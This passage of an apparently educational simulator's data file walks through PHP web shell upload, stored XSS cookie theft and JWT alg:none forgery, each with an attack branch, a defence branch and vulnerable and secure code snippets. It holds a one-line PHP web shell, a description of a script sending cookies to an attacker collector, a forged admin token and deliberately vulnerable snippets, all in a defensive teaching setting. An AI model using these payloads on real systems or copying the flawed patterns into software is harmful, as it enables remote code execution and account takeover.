              "The attacker sends the multipart shell.php file with a spoofed image/jpeg Content-Type through the edge WAF.",
            nodeStates: {
              attacker: "UPLOAD .PHP",
              waf: "INSPECT",
            },
            facts: [
              { label: "Layer 1", value: "WAF Detects Extension & <?php" },
              { label: "Layer 2", value: "Magic Bytes Check + Non-Exec" },
            ],
          },
          {
            title: "WAF & Guard Block PHP Script",
            summary: ".php extension and <?php signature rejected + logged to SIEM",
            detail:
              "The WAF detects the .php extension and PHP opening tag inside a payload claiming to be JPEG, blocks the upload before it touches disk, and fires a SIEM alert.",
            nodeStates: {
              waf: "BLOCK",
              "web-server": "NON-EXEC",
              siem: "ALERT",
            },
            facts: [
              { label: "HTTP Status", value: "403 Forbidden" },
              { label: "Folder Policy", value: "PHP execution disabled in /uploads/" },
            ],
          },
          {
            title: "Upload Rejected & Server Protected",
            summary: "No malicious file is stored or executed",
            detail:
              "The attacker receives 403 Forbidden. Even if a polyglot image file were uploaded, the storage directory disables PHP-FPM and renames files to UUIDs.",
            nodeStates: {
              attacker: "403 BLOCKED",
              "web-server": "SECURE",
            },
            facts: [
              { label: "Stored File", value: "0 bytes (Rejected)" },
              { label: "RCE Risk", value: "Zero (PHP Handler Disabled)" },
            ],
          },
        ],
        events: {
          "php2shell-def-1": {
            packetLabel: "POST /upload.php (shell.php)",
            info: 'POST /upload.php multipart filename="shell.php"',
          },
          "php2shell-def-2": {
            packetLabel: "SIEM Alert: PHP_WEBSHELL_UPLOAD_BLOCKED",
            info: "BLOCKED PHP web shell upload (CWE-434) from 198.51.100.44",
            inspector: {
              telemetry: {
                sensor: "WAF + File Upload Guard",
                ruleName: "Block PHP Extension & Web Shell Payload Uploads",
                matchedInput: 'filename="shell.php" | <?php echo shell_exec($_GET["cmd"]); ?>',
                explanation:
                  "Upload Guard validates extensions against an allowlist (.jpg, .png, .webp) and inspects image magic bytes (FF D8 FF). The MIME mismatch and <?php tag trigger an immediate block.",
                mitigationHint:
                  "Store uploads outside webroot / private S3, rename to UUIDs, and disable PHP-FPM in /uploads/.",
              },
            },
          },
          "php2shell-def-3": {
            packetLabel: "403 Forbidden (File type disallowed)",
            info: "HTTP/1.1 403 Forbidden (Invalid file extension & contents)",
          },
        },
        outro: {
          title: "PHP2Shell Prevented",
          subtitle: "Magic-byte validation + non-executable folder closed the RCE path",
          summary:
            "By rejecting script extensions, verifying binary file signatures (magic bytes), and disabling PHP execution in upload directories, Web Shell scripts can neither be stored nor run.",
          facts: [
            { label: "Input Validation", value: "Extension Allowlist + Magic Bytes" },
            { label: "Server Hardening", value: "Non-Exec /uploads/ + UUID Rename" },
          ],
        },
      },
    },
  },

  "xss-session-hijack": {
    name: "Stored XSS",
    subtitle: "Script injection & session hijacking",
    overview: {
      fullName: "Stored Cross-Site Scripting (XSS) to Session Hijacking",
      description:
        "An attacker persists malicious HTML/JavaScript in the application database (for example, a comment field). Every victim who loads that page executes the script in their browser and exfiltrates their session cookie to the attacker's server.",
      facts: [
        { label: "Category", value: "Web / AppSec (OWASP A03)" },
        { label: "Weakness", value: "CWE-79 (Improper Neutralization)" },
        { label: "ATT&CK", value: "T1185 (Browser Session Hijacking)" },
        { label: "Vector", value: "Unescaped HTML comments" },
        { label: "Mitigation", value: "Output Encoding + CSP + HttpOnly" },
      ],
    },
    mitigation: {
      title: "Apply automatic HTML escaping + HttpOnly cookies + strict CSP",
      vulnerableSnippet: `// Vulnerable: injects raw input into the DOM
commentBox.innerHTML = comment.text;`,
      secureSnippet: `// Secure: render as plain text + HttpOnly cookie + CSP header
commentBox.textContent = comment.text;
// Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
// Content-Security-Policy: default-src 'self'; script-src 'self'`,
      explanation:
        "Rendering via textContent/JSX escaping prevents <script> tags from executing as code. The HttpOnly flag hides document.cookie from JavaScript, and CSP blocks inline scripts as well as outbound exfiltration.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "Web Forum", address: "203.0.113.10" },
          database: { name: "Comments DB", address: "10.0.20.30" },
          "victim-browser": { name: "Victim Browser", address: "192.0.2.15" },
          "c2-server": { name: "Collector Server", address: "198.51.100.99" },
        },
        steps: [
          {
            title: "Persist XSS Payload on Server",
            summary: "Attacker posts a comment containing a <script> tag",
            detail:
              "The attacker submits a JavaScript payload in the comment field without sanitization, and the Web Forum saves it verbatim into the database.",
            nodeStates: {
              attacker: "INJECT",
              database: "STORED",
            },
            facts: [
              { label: "Endpoint", value: "POST /api/comments" },
              { label: "Payload", value: "<script>fetch(...)</script>" },
            ],
          },
          {
            title: "Victim Loads Infected Page",
            summary: "Victim's browser automatically executes the script",
            detail:
              "When the victim opens the forum thread, the server renders the raw comment into HTML. The victim's browser cannot distinguish genuine app code from the attacker's script.",
            nodeStates: {
              "victim-browser": "JS EXECUTED",
            },
            facts: [
              { label: "Context", value: "Origin forum.example.com" },
              { label: "DOM Access", value: "document.cookie readable" },
            ],
          },
          {
            title: "Session Cookie Exfiltrated",
            summary: "Victim's session token is sent to Collector Server",
            detail:
              "Because the cookie lacks the HttpOnly attribute, the script reads document.cookie and transmits it to the attacker-controlled server.",
            nodeStates: {
              "c2-server": "SESSION STOLEN",
            },
            facts: [
              { label: "Impact", value: "Account Takeover (ATO)" },
              { label: "Leaked Data", value: "session=eyJ..." },
            ],
          },
        ],
        events: {
          "xss-atk-1": {
            packetLabel: "POST /api/comments (<script>...)",
            info: "POST /api/comments Stored XSS payload",
            inspector: {
              seenOn: "Public Edge → Web Forum",
              highlights: [
                {
                  label: "Stored XSS Payload",
                  explanation:
                    "The <script> tag will execute in every page visitor's browser if rendered directly into HTML.",
                },
              ],
            },
          },
          "xss-atk-2": {
            packetLabel: "INSERT INTO comments (raw)",
            info: "Stores <script> string without sanitization",
          },
          "xss-atk-3": {
            packetLabel: "200 OK (HTML contains <script>)",
            info: "Forum page HTML embeds malicious comment",
          },
          "xss-atk-4": {
            packetLabel: "GET /?c=session=eyJ... (Exfil)",
            info: "Script sends victim's document.cookie to attacker collector",
          },
        },
        outro: {
          title: "Victim Session Hijacked",
          subtitle: "Script executed inside the application's trusted origin",
          summary:
            "Without output encoding, HttpOnly cookies, and CSP, a single malicious comment is enough to take over every visitor's account.",
          facts: [
            { label: "Root Cause", value: "innerHTML / raw HTML" },
            { label: "Remediation", value: "Escaping + CSP + HttpOnly" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "WAF", address: "203.0.113.5" },
          "web-server": { name: "Web Forum", address: "203.0.113.10" },
          "victim-browser": { name: "Victim Browser", address: "192.0.2.15" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "HTML Escaped & CSP Header Active",
            summary: "<script> is encoded as &lt;script&gt;",
            detail:
              "The application HTML-entity-encodes output on render and sends Content-Security-Policy headers along with HttpOnly cookies.",
            nodeStates: {
              "web-server": "ESCAPED + CSP",
              "victim-browser": "SECURE",
            },
            facts: [
              { label: "Encoding", value: "&lt;script&gt; renders as text" },
              { label: "Cookie Flag", value: "HttpOnly; Secure" },
            ],
          },
          {
            title: "CSP Violation Report Dispatched",
            summary: "Browser blocks execution & notifies report endpoint",
            detail:
              "Even if a markup injection flaw exists, CSP blocks inline scripts and connect-src 'self' stops exfiltration while sending telemetry to SIEM.",
            nodeStates: {
              siem: "CSP REPORT",
            },
            facts: [
              { label: "Script Execution", value: "Blocked" },
              { label: "Cookie Leak", value: "0 bytes" },
            ],
          },
        ],
        events: {
          "xss-def-1": {
            packetLabel: "200 OK (Escaped + CSP + HttpOnly)",
            info: "Comment safely escaped + CSP header active",
          },
          "xss-def-2": {
            packetLabel: "CSP Violation Report → SIEM",
            info: "CSP blocked inline script & exfiltration",
            inspector: {
              telemetry: {
                sensor: "Browser Content Security Policy",
                ruleName: "Block Inline Scripts & Outbound Exfiltration",
                matchedInput: "script-src 'self'; connect-src 'self'",
                explanation:
                  "Output encoding neutralizes HTML tags, HttpOnly hides cookies from JS, and CSP provides a final safety net in the browser.",
              },
            },
          },
        },
        outro: {
          title: "XSS Prevented in Depth",
          subtitle: "Output encoding + CSP + HttpOnly stopped session hijacking",
          summary:
            "With these three layers of defense, the comment payload renders harmlessly as plain text and user sessions stay protected.",
          facts: [
            { label: "Layer 1", value: "Contextual HTML Escaping" },
            { label: "Layers 2 & 3", value: "HttpOnly Cookie + CSP" },
          ],
        },
      },
    },
  },

  "jwt-alg-none": {
    name: "JWT alg: none",
    subtitle: "Unsigned token forgery",
    overview: {
      fullName: "JWT Algorithm 'none' Attack & Privilege Escalation",
      description:
        "If a JWT verification library trusts the 'alg' header inside a raw client token, an attacker can switch the algorithm to 'none', alter the role claim to 'admin', and strip the cryptographic signature.",
      facts: [
        { label: "Category", value: "Authentication & IAM (OWASP A07)" },
        { label: "Weakness", value: "CWE-347 (Improper Signature Verification)" },
        { label: "ATT&CK", value: "T1550.001 (Application Access Token)" },
        { label: "Structure", value: "Header.Payload.(Empty Signature)" },
        { label: "Mitigation", value: "Pin Algorithm (algorithms: ['RS256'])" },
      ],
    },
    mitigation: {
      title: "Always enforce an explicit server-side algorithm allowlist",
      vulnerableSnippet: `// Vulnerable: blindly trusts the "alg" header from the client token
const claims = jwt.decode(token); // or verify without the algorithms option`,
      secureSnippet: `// Secure: enforce RS256 and explicitly reject alg=none
const claims = jwt.verify(token, PUBLIC_KEY, {
  algorithms: ["RS256"],
  issuer: "https://auth.example.com",
});`,
      explanation:
        "Never use jwt.decode() for authorization or let the token choose its own algorithm. Always pin jwt.verify() to a specific asymmetric or HMAC algorithm.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "API Gateway", address: "203.0.113.10" },
          "app-server": { name: "Admin Service", address: "10.0.10.20" },
        },
        steps: [
          {
            title: "Tamper JWT Header & Claims",
            summary: "Set alg to 'none' and role to 'admin'",
            detail:
              'The attacker decodes a standard user token, changes the header to {"alg":"none"}, elevates role to "admin", and strips the signature after the second dot.',
            nodeStates: {
              attacker: "FORGED TOKEN",
            },
            facts: [
              { label: "New Header", value: '{"alg":"none","typ":"JWT"}' },
              { label: "New Payload", value: '{"sub":"1001","role":"admin"}' },
            ],
          },
          {
            title: "API Gateway Accepts Unsigned Token",
            summary: "Verifier skips signature validation",
            detail:
              "Because the API Gateway reads alg=none from the token without restricting allowed algorithms, the unsigned token is accepted as valid.",
            nodeStates: {
              "web-server": "VERIFY BYPASS",
              "app-server": "ADMIN ACCESS",
            },
            facts: [
              { label: "Endpoint", value: "GET /api/admin/users" },
              { label: "Parsed Role", value: "admin" },
            ],
          },
        ],
        events: {
          "jwt-atk-1": {
            packetLabel: "Bearer JWT (alg: none, role: admin)",
            info: "GET /api/admin/users with unsigned JWT alg=none",
            inspector: {
              seenOn: "Public Edge → API Gateway",
              highlights: [
                {
                  label: "Forged JWT Token (Empty Signature)",
                  explanation:
                    "Notice the section after the second dot is empty. Vulnerable servers allow empty verification when alg equals 'none'.",
                },
              ],
              decodedSections: [
                {
                  title: "Decoded JWT",
                  entries: [
                    {
                      key: "Header",
                      value: '{"alg":"none","typ":"JWT"}',
                      note: "Disables cryptographic validation.",
                    },
                    {
                      key: "Payload",
                      value: '{"sub":"1001","role":"admin"}',
                      note: "Privilege escalated by attacker.",
                    },
                    { key: "Signature", value: "<EMPTY>" },
                  ],
                },
              ],
            },
          },
          "jwt-atk-2": {
            packetLabel: "Forward request (X-Role: admin)",
            info: "Gateway trusts role=admin claim without signature",
          },
          "jwt-atk-3": {
            packetLabel: "200 OK (Full User Directory)",
            info: "HTTP/1.1 200 OK (Sensitive admin data leaked)",
          },
        },
        outro: {
          title: "Privilege Escalation Succeeded",
          subtitle: "Token claims trusted without cryptographic verification",
          summary:
            "An attacker can impersonate any user simply by modifying Base64URL text in the JWT payload when the algorithm is not pinned server-side.",
          facts: [
            { label: "Root Cause", value: "Algorithm read from token header" },
            { label: "Remediation", value: "algorithms: ['RS256'] required" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "WAF", address: "203.0.113.5" },
          "web-server": { name: "API Gateway", address: "203.0.113.10" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "Verifier Rejects alg=none",
            summary: "RS256 allowlist rejects unsigned token",
            detail:
              "The API Gateway locks jwt.verify() to RS256 only. Any token with alg=none immediately fails verification and triggers an IAM alert.",
            nodeStates: {
              "web-server": "401 REJECTED",
              siem: "FORGED TOKEN",
            },
            facts: [
              { label: "Policy", value: "algorithms: ['RS256']" },
              { label: "Status", value: "401 Unauthorized" },
            ],
          },
        ],
        events: {
          "jwt-def-1": {
            packetLabel: "Bearer JWT (alg: none)",
            info: "GET /api/admin/users with JWT alg=none",
          },
          "jwt-def-2": {
            packetLabel: "IAM Alert: JWT_DISALLOWED_ALG",
            info: "Rejected JWT alg=none (only RS256 permitted)",
            inspector: {
              telemetry: {
                sensor: "JWT Auth Verifier",
                ruleName: "Reject JWT Algorithms Outside RS256 Allowlist",
                matchedInput: 'Header {"alg":"none","typ":"JWT"}',
                explanation:
                  "Server-side algorithm allowlisting ensures tokens cannot downgrade cryptography to 'none' or HS256 (key confusion).",
              },
            },
          },
          "jwt-def-3": {
            packetLabel: "401 Invalid Signature / Algorithm",
            info: "HTTP/1.1 401 Unauthorized",
          },
        },
        outro: {
          title: "JWT Forgery Thwarted",
          subtitle: "Algorithm pinning closed the downgrade flaw",
          summary:
            "Pinning the verification algorithm on the server and rejecting unsigned tokens completely stops privilege escalation.",
          facts: [
            { label: "Control", value: "Algorithm Pinning (RS256)" },
            { label: "Outcome", value: "401 + SIEM Alert" },
          ],
        },
      },
    },
  },
};
